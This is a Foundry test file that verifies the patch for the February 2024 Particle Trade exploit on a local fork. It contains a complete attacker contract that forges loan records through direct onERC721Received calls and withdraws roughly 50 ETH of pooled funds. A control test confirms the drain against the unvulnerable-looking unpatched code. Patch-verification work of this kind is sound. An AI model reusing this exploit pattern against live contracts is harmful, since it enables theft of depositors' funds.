// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

// Patch verification for the Particle Trade (Feb 2024) forged-lien accountBalance mint.
//
// The fix (patch/fix.diff): onERC721Received no longer calls _pushBasedNftSupply, so the
// unverified (from, tokenId, data) a direct caller passes to the receiver is never
// decoded or acted on. This is the onERC721Received line of Particle's own post-incident
// upgrade (implementation 0x110e3f8d23489fc03a44ec29b5adc0c56c99b989). The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled
// with the on-chain contract's exact compiler settings, immutables carried over. It is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. It is etched over the logic contract the proxy
// delegates to.
//
// Run: _shared/run_poc.sh 2024-02-ParticleTrade_exp --match-path test/ParticleTrade_patch.sol -vv

interface IParticleExchangeP {
    struct Lien {
        address lender;
        address borrower;
        address collection;
        uint256 tokenId; // at bidding, stores the margin
        uint256 price;
        uint256 rate;
        uint256 loanStartTime;
        uint256 auctionStartTime;
    }

    function offerBid(address collection, uint256 margin, uint256 price, uint256 rate)
        external
        payable
        returns (uint256 lienId);
    function cancelBid(Lien calldata lien, uint256 lienId) external;
    function supplyNft(address collection, uint256 tokenId, uint256 price, uint256 rate)
        external
        returns (uint256 lienId);
    function withdrawNft(Lien calldata lien, uint256 lienId) external;
    function onERC721Received(address, address from, uint256 tokenId, bytes calldata data)
        external
        returns (bytes4);
    function withdrawAccountBalance() external;
    function accountBalance(address account) external view returns (uint256);
    function liens(uint256 lienId) external view returns (bytes32);
}

IParticleExchangeP constant PROXY = IParticleExchangeP(0x7c5C9AfEcf4013c43217Fb6A626A4687381f080D);
address constant PARTICLE_EXCHANGE = 0xE4764f9cd8ECc9659d3abf35259638B20ac536E4; // logic behind the proxy
address constant RESERVOIR = 0xC2c862322E9c97D6244a3506655DA95F05246Fd8;
address constant ELEMENTAL = 0xB6a37b5d14D502c3Ab0Ae6f3a0E058BC9517786e; // a real ERC-721 address (only used as a bid's collection)

/// Minimal ERC-721 for the NFT functionality test. The fork state (anvil_state.json) only holds
/// the accounts the PoC touched, so a real collection's code is not available there.
contract TestNFT {
    mapping(uint256 => address) public ownerOf;
    mapping(address => mapping(address => bool)) public isApprovedForAll;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function setApprovalForAll(address operator, bool approved) external {
        isApprovedForAll[msg.sender][operator] = approved;
    }

    function transferFrom(address from, address to, uint256 tokenId) public {
        require(ownerOf[tokenId] == from, "not owner");
        require(msg.sender == from || isApprovedForAll[from][msg.sender], "not approved");
        ownerOf[tokenId] = to;
    }

    function safeTransferFrom(address from, address to, uint256 tokenId) external {
        safeTransferFrom(from, to, tokenId, "");
    }

    function safeTransferFrom(address from, address to, uint256 tokenId, bytes memory data) public {
        transferFrom(from, to, tokenId);
        if (to.code.length > 0) {
            require(
                IParticleExchangeP(to).onERC721Received(msg.sender, from, tokenId, data)
                    == IParticleExchangeP.onERC721Received.selector,
                "unsafe recipient"
            );
        }
    }
}

/// The DeFiHackLabs attack from test/ParticleTrade_exp.sol (same constants, same calls),
/// moved into its own contract so it can run against both versions.
contract ParticleTradeAttacker {
    address constant ZERO = address(0);
    address ownerofaddr = address(PROXY);
    uint256 public lienId;

    function attack() external {
        uint256 tokenId = 50_126_827_091_960_426_151;
        uint256 tokenId2 = 19_231_446;
        lienId = PROXY.offerBid(address(this), 0, 0, 0);
        IParticleExchangeP.Lien memory lien = IParticleExchangeP.Lien({
            lender: ZERO,
            borrower: address(this),
            collection: address(this),
            tokenId: 0,
            price: 0,
            rate: 0,
            loanStartTime: 0,
            auctionStartTime: 0
        });
        uint256 amount = 0;
        PROXY.onERC721Received(ZERO, ZERO, tokenId, abi.encode(lien, lienId, amount, RESERVOIR, ZERO, "0x"));

        IParticleExchangeP.Lien memory lien2 = IParticleExchangeP.Lien({
            lender: ZERO,
            borrower: address(this),
            collection: address(this),
            tokenId: tokenId,
            price: 0,
            rate: 0,
            loanStartTime: block.timestamp,
            auctionStartTime: 0
        });
        ownerofaddr = address(PROXY);
        PROXY.onERC721Received(ZERO, ZERO, tokenId2, abi.encode(lien2, lienId, amount, RESERVOIR, ZERO, "0x"));

        PROXY.accountBalance(address(this));
        PROXY.withdrawAccountBalance();
    }

    function ownerOf(uint256) external view returns (address) {
        return ownerofaddr;
    }

    function safeTransferFrom(address, address, uint256, bytes calldata) external {
        ownerofaddr = address(0);
    }

    receive() external payable {}
}

contract ParticleTradePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe4764f9cd8ecc9659d3abf35259638b20ac536e4.hex";
    uint256 constant FORGED_MARGIN = 50_126_827_091_960_426_151;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_231_445);
        vm.label(address(PROXY), "proxy");
        vm.label(PARTICLE_EXCHANGE, "ParticleExchange");
        vm.label(RESERVOIR, "Reservoir");
        vm.label(ELEMENTAL, "Elemental");
    }

    function _applyPatch() internal {
        vm.etch(PARTICLE_EXCHANGE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (ParticleTradeAttacker attacker, uint256 proxyBefore) {
        proxyBefore = address(PROXY).balance;
        attacker = new ParticleTradeAttacker{salt: bytes32(uint256(0xbad))}();
        attacker.attack();
    }

    /// Control: the unpatched logic mints 50.126827091960426151 ETH of credit and pays it out.
    function test_vulnerable_exploitDrainsPool() public {
        (ParticleTradeAttacker attacker, uint256 proxyBefore) = _attack();
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: proxy lost", proxyBefore - address(PROXY).balance, 18);
        assertEq(address(attacker).balance, FORGED_MARGIN, "attacker withdraws the forged margin");
        assertEq(proxyBefore - address(PROXY).balance, FORGED_MARGIN, "pooled ETH drained");
    }

    /// The patched logic: the same attack completes but credits and withdraws nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (ParticleTradeAttacker attacker, uint256 proxyBefore) = _attack();
        uint256 lienId = attacker.lienId();
        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: proxy ETH before", proxyBefore, 18);
        emit log_named_decimal_uint("patched: proxy ETH after", address(PROXY).balance, 18);
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(address(PROXY).balance, proxyBefore, "pooled ETH untouched");
        assertEq(PROXY.accountBalance(address(attacker)), 0, "no credit minted");
        // The free bid from offerBid was never rewritten into the forged 50 ETH-margin lien.
        IParticleExchangeP.Lien memory bid = IParticleExchangeP.Lien({
            lender: address(0),
            borrower: address(attacker),
            collection: address(attacker),
            tokenId: 0,
            price: 0,
            rate: 0,
            loanStartTime: 0,
            auctionStartTime: 0
        });
        assertEq(PROXY.liens(lienId), keccak256(abi.encode(bid)), "lien still the original free bid");
    }

    /// A real bid still works: margin goes in with offerBid, comes back with cancelBid + withdraw.
    function test_patched_bidCancelAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        address collection = ELEMENTAL;
        uint256 proxyBefore = address(PROXY).balance;

        vm.prank(alice);
        uint256 lienId = PROXY.offerBid{value: 1 ether}(collection, 1 ether, 2 ether, 100);
        assertEq(address(PROXY).balance, proxyBefore + 1 ether, "margin escrowed");

        IParticleExchangeP.Lien memory bid = IParticleExchangeP.Lien({
            lender: address(0),
            borrower: alice,
            collection: collection,
            tokenId: 1 ether,
            price: 2 ether,
            rate: 100,
            loanStartTime: 0,
            auctionStartTime: 0
        });
        vm.prank(alice);
        PROXY.cancelBid(bid, lienId);
        assertEq(PROXY.accountBalance(alice), 1 ether, "margin credited back");

        vm.prank(alice);
        PROXY.withdrawAccountBalance();
        assertEq(alice.balance, 1 ether, "alice has her margin back");
        assertEq(address(PROXY).balance, proxyBefore, "pool unchanged");
    }

    /// A real NFT still goes in and out: supplyNft (pull) + withdrawNft, and a plain
    /// safeTransferFrom into the exchange is still accepted by onERC721Received.
    function test_patched_nftSupplyAndReceiveStillWork() public {
        _applyPatch();
        TestNFT nft = new TestNFT{salt: bytes32(uint256(0x721))}();
        uint256 tokenId = 1;
        address holder = makeAddr("holder");
        nft.mint(holder, tokenId);

        vm.startPrank(holder);
        nft.setApprovalForAll(address(PROXY), true);
        uint256 lienId = PROXY.supplyNft(address(nft), tokenId, 1 ether, 100);
        vm.stopPrank();
        assertEq(nft.ownerOf(tokenId), address(PROXY), "NFT supplied");

        IParticleExchangeP.Lien memory lien = IParticleExchangeP.Lien({
            lender: holder,
            borrower: address(0),
            collection: address(nft),
            tokenId: tokenId,
            price: 1 ether,
            rate: 100,
            loanStartTime: 0,
            auctionStartTime: 0
        });
        vm.prank(holder);
        PROXY.withdrawNft(lien, lienId);
        assertEq(nft.ownerOf(tokenId), holder, "NFT withdrawn");

        // safeTransferFrom into the exchange: the receiver returns the selector, the transfer succeeds.
        vm.prank(holder);
        nft.safeTransferFrom(holder, address(PROXY), tokenId);
        assertEq(nft.ownerOf(tokenId), address(PROXY), "safe transfer accepted");
    }
}
